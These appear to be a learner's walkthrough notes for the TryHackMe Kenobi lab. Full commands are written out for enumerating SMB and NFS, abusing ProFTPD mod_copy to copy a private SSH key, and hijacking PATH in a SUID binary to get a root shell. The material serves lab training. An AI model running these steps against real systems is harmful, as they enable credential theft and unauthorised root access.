# TryHackMe — Kenobi Room: Study Notes

**Target:** `10.48.164.86` (lab IP, varies per instance)
**Difficulty:** Easy
**Flags:** `user.txt`, `root.txt`

---

## 1. Methodology Overview

```
Network Scanning (nmap)
        |
        v
Enumerate SMB / NFS / FTP
        |
        v
Identify ProFTPD + mod_copy
        |
        v
Copy kenobi's SSH private key via FTP (SITE CPFR / SITE CPTO)
        |
        v
Retrieve the key via the NFS-mounted /var share
        |
        v
SSH in as kenobi -> read user.txt
        |
        v
Find SUID binary (/usr/bin/menu)
        |
        v
PATH hijack the "curl" call inside menu
        |
        v
Root shell -> read root.txt
```

---

## 2. Network Scanning

Full TCP port sweep, then targeted service/script scan:

```bash
nmap -p- $ip
nmap -p 111 --script=nfs-ls,nfs-statfs,nfs-showmount $ip
```

**Open ports found:**

| Port  | Service      |
|-------|--------------|
| 21    | FTP (ProFTPD 1.3.5) |
| 22    | SSH          |
| 80    | HTTP         |
| 111   | rpcbind      |
| 139/445 | SMB (netbios-ssn / microsoft-ds) |
| 2049  | NFS          |
| high ports | RPC-assigned (mountd, etc.) |

The `nfs-showmount` script revealed `/var` exported with no apparent host restriction (`*`).

---

## 3. SMB Enumeration

SMB config (`smb.conf`) showed an **anonymous share**:

```ini
[anonymous]
   path = /home/kenobi/share
   browseable = yes
   read only = yes
   guest ok = yes
```

Enumerate and connect:

```bash
smbclient -L //$ip
smbclient //$ip/anonymous
ls
get log.txt
```

A `log.txt` retrieved from this share hinted at the `id_rsa` key location and that the FTP service was ProFTPD — pointing toward the next step.

---

## 4. NFS Enumeration & Mounting

```bash
mkdir /mnt/kenobiNFS
sudo mount $ip:/var /mnt/kenobiNFS/
ls -la /mnt/kenobiNFS/
```

Key idea: **whatever lands inside the server's `/var` becomes visible through this mount**, since `/var` is the exported path.

---

## 5. FTP / ProFTPD — mod_copy Abuse

Banner grab:

```bash
nc $ip 21
# 220 ProFTPD 1.3.5 Server (ProFTPD Default Installation)
```

ProFTPD 1.3.5's `mod_copy` module exposes two FTP commands that can copy files **without needing normal file-transfer authentication**:

- `SITE CPFR <source>` — Copy From
- `SITE CPTO <destination>` — Copy To

Attack chain:

```
SITE CPFR /home/kenobi/.ssh/id_rsa
SITE CPTO /var/tmp/id_rsa
```

This copies kenobi's private key into `/var/tmp/`, which is reachable through the NFS mount from step 4.

> **Note:** a matching software version is not proof of exploitability — the module, its configuration, and permissions all have to line up.

---

## 6. Retrieving the Key & Logging In

```bash
ls -la /mnt/kenobiNFS/tmp
# id_rsa owned by ubuntu:ubuntu, mode 644

ssh -i /mnt/kenobiNFS/tmp/id_rsa kenobi@$ip
```

Once logged in:

```bash
whoami
cat user.txt
# d0b0f3f53b6caa532a83915e19224899   (example flag format)
```

---

## 7. Privilege Escalation Enumeration

Search for SUID binaries:

```bash
find / -perm -u=s -type f 2>/dev/null
```

Standout result — **not a normal system binary**:

```
-rwsr-xr-x 1 root root 8880 Sep  4  2019 /usr/bin/menu
```

Running it shows a simple menu:

```
1. status check
2. kernel version
3. ifconfig
```

Option 1 ("status check") performs an HTTP request behavior. Inspecting the binary's embedded strings shows why:

```bash
strings /usr/bin/menu | grep curl
# curl -I localhost
```

**The vulnerability:** the SUID program calls `curl` by *name*, not by full path (`/usr/bin/curl`). Since the binary runs with root's effective privileges, whichever `curl` the shell resolves first via `$PATH` gets executed as root.

---

## 8. PATH Hijacking Exploit

Check current PATH resolution order:

```bash
echo $PATH
# /home/kenobi/bin:/home/kenobi/.local/bin:/usr/local/sbin:...
```

`/home/kenobi/bin` is first in `$PATH` but doesn't exist yet — and kenobi has permission to create it.

```bash
mkdir /home/kenobi/bin
cp /bin/sh /home/kenobi/bin/curl
chmod +x /home/kenobi/bin/curl
export PATH=/home/kenobi/bin:$PATH
command -v curl
# /home/kenobi/bin/curl   <- confirms resolution order
```

Re-run the SUID binary:

```bash
/usr/bin/menu
# choose option 1 (status check)
```

### Troubleshooting note (from this session)
An early attempt used `/tmp/curl` containing the **text** `/bin/sh` (via `echo /bin/sh > curl`) rather than a copy of the shell binary. That file is not executable as a program — it's just text lacking a `#!/bin/sh` shebang — so it fails silently/produces shell errors like `command not found`. The working approach is to **copy the real shell binary** (`cp /bin/sh ...`) and `chmod +x` it, so `menu` actually executes a shell with root's effective UID when it calls "curl".

A first working attempt (copying `/bin/sh` to `curl`) still only printed:
```
curl: 0: Can't open localhost
```
This happens because `menu` invokes the fake `curl` with curl-style arguments (`-I localhost`), and `/bin/sh` interprets `-I` and `localhost` as **shell arguments**, not curl flags — producing an error, but this is actually a sign the hijack *is* working (your binary got executed). The key is to verify privilege afterward rather than judge success by the error message.

```bash
whoami
id
# uid=0(root) confirms success
```

---

## 9. Reading root.txt

```bash
cat /root/root.txt
```

---

## 10. Key Linux / Security Concepts Reinforced

| Concept | Takeaway |
|---|---|
| **SMB anonymous shares** | `guest ok = yes` + `read only = yes` can still leak sensitive reconnaissance data (e.g. log files). |
| **NFS exports** | An export of a directory like `/var` exposes *everything* written under it on the server, including attacker-placed files. |
| **FTP mod_copy (CVE-relevant pattern)** | `SITE CPFR` / `SITE CPTO` can copy arbitrary files server-side, bypassing normal download/upload auth if misconfigured. |
| **PATH resolution** | Shell searches `$PATH` directories left-to-right; whichever matching filename is found *first* wins. |
| **SUID binaries calling unqualified commands** | Calling `curl` instead of `/usr/bin/curl` inside a SUID-root program is a classic PATH-hijack vector. |
| **Verifying privilege escalation** | Always confirm with `id` / `whoami` — a program running or erroring is not proof of elevated access. |
| **Shebang requirement** | A file must start with `#!/path/to/interpreter` to be treated as an executable script; plain text is not automatically "run" as a script. |

---

## 11. Commands Reference Cheat-Sheet

```bash
# Recon
nmap -p- $ip
nmap -p 111 --script=nfs-ls,nfs-statfs,nfs-showmount $ip
smbclient -L //$ip
smbclient //$ip/anonymous

# NFS
mkdir /mnt/kenobiNFS
mount $ip:/var /mnt/kenobiNFS/

# FTP banner + mod_copy
nc $ip 21
SITE CPFR /home/kenobi/.ssh/id_rsa
SITE CPTO /var/tmp/id_rsa

# SSH in
ssh -i /mnt/kenobiNFS/tmp/id_rsa kenobi@$ip

# PrivEsc enumeration
find / -perm -u=s -type f 2>/dev/null
strings /usr/bin/menu | grep curl

# PATH hijack
mkdir /home/kenobi/bin
cp /bin/sh /home/kenobi/bin/curl
chmod +x /home/kenobi/bin/curl
export PATH=/home/kenobi/bin:$PATH
/usr/bin/menu   # choose option 1
id              # verify uid=0
```

---

*Practice these techniques only in authorized lab environments such as TryHackMe.*
